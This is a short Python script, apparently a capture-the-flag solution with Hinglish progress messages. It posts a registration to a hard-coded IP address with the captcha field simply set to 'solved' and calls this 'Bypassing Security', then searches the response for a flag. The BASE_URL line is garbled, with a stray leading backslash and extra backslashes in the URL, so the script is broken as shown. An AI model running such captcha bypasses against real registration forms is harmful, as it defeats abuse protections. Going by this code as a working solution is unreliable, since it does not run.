import requests
\BASE_URL = "\\\\http://51.195.24.179:8000"
REGISTER_ENDPOINT = f"{BASE_URL}/register"

def solve_challenge():
    print("Challenge Shuru Ho Raha Hai...")

    session = requests.Session()

    print("Connection banaya ja raha hai...")
    initial_response = session.get(BASE_URL)
    
    payload = {
        "username": "Faiyaz_Pro_Coder",
        "email": "faiyaz@example.com",
        "captcha": "solved" 
    }

    print("Data bheja ja raha hai (Bypassing Security)...")
    response = session.post(REGISTER_ENDPOINT, data=payload)

    if response.status_code == 200:
        print("Registration Successful!")
        if "Flag" in response.text or "FLAG{" in response.text:
            print("FLAG MIL GAYA: ", response.text)
        else:
            print("Register toh ho gaya par Flag nahi dikha. Response check karein.")
    else:
        print("Error: Server ne mana kar diya. Status Code:", response.status_code)

if __name__ == "__main__":
    solve_challenge()
